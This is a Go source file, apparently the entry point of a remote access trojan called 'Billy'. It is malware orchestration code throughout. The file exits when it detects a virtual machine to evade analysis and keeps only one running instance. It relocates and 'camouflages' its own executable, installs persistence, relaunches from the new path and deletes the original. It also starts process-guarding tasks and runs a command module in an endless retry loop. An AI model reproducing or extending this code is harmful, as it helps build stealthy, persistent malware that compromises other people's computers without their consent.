package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/dependencies"
	"Billy/agent/internal/logger"
	"Billy/agent/internal/modcore"
	"Billy/domain/errs"
	"context"
	"errors"
	"fmt"
	"log/slog"
	"os"
	"time"
)

func Run() {
	logger.Setup()

	if !virtualization.New().Check() {
		os.Exit(0)
	}

	lockFile, acquired := acquireSingleInstance()
	if !acquired {
		slog.Info("[!] Another instance detected, exiting")
		os.Exit(0)
	}
	defer lockFile.Close()

	if !persistence.New().CheckExists() {
		if err := selfInstalling(); err != nil {
			slog.Error("self installation failed", slog.Any("error", err))
		}
		os.Exit(0)
	}

	defer func() {
		if r := recover(); r != nil {
			slog.Error("panic recovered", slog.Any("panic", r))
		}
	}()

	guardprocesses.New().BackgroundTasks()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	for attempt := 0; ; attempt++ {
		if ctx.Err() != nil {
			return
		}

		start := time.Now()
		slog.Info("Starting ModCore subsystem...")

		err := runOnce(ctx)
		if errors.Is(err, errs.ErrConfigIsNotConfigured) {
			slog.Error("agent is not configured", slog.Any("error", err))
			os.Exit(0)
		}

		slog.Error("critical error in ModCore", slog.Any("error", err), slog.Duration("uptime", time.Since(start)))

		if ctx.Err() != nil {
			return
		}

		delay := retryDelay(attempt)
		slog.Info("waiting before retry", slog.Duration("delay", delay))

		select {
		case <-ctx.Done():
			return
		case <-time.After(delay):
		}
	}
}

func runOnce(ctx context.Context) error {
	deps, err := dependencies.NewDependencies()
	if err != nil {
		return err
	}
	defer deps.Close()

	return modcore.New(deps).Start(ctx)
}

func retryDelay(attempt int) time.Duration {
	const (
		base = 5 * time.Second
		max  = 5 * time.Minute
	)

	delay := base
	for i := 0; i < attempt && delay < max; i++ {
		delay *= 2
	}
	if delay > max {
		delay = max
	}

	return delay
}

func selfInstalling() error {
	originalPath, err := os.Executable()
	if err != nil {
		return fmt.Errorf("cannot resolve self path: %w", err)
	}

	masq := masquerading.New()

	newPath, err := masq.Relocate()
	if err != nil {
		return err
	}

	if err := masq.Camouflage(newPath); err != nil {
		slog.Warn(fmt.Sprintf("camouflage failed: %v", err))
	}

	if err := persistence.New().Setup(); err != nil {
		return err
	}

	if err := relaunch(newPath); err != nil {
		return err
	}

	return cleanupOriginal(originalPath)
}
